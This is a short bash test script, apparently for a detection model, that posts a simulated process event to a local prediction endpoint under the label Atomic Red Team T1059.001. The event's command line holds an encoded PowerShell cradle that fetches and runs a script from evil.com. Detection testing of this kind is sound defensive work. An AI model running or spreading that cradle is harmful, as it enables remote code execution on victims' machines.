#!/bin/bash
# Atomic Red Team Test - T1059.001 (Encoded PowerShell Execution)
echo "[+] Executing T1059.001 - Encoded PowerShell Payload"
curl -s -X POST "http://localhost:8080/predict" \
  -H "Content-Type: application/json" \
  -d '{
    "user": "victim_user",
    "command_line": "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB2AGkAbAAuAGMAbwBtAC8AcwAuAHAAcwAxACcAKQ==",
    "process_name": "powershell.exe",
    "parent_process_name": "cmd.exe",
    "bytes_out": 15400,
    "dest_port": 80
  }'
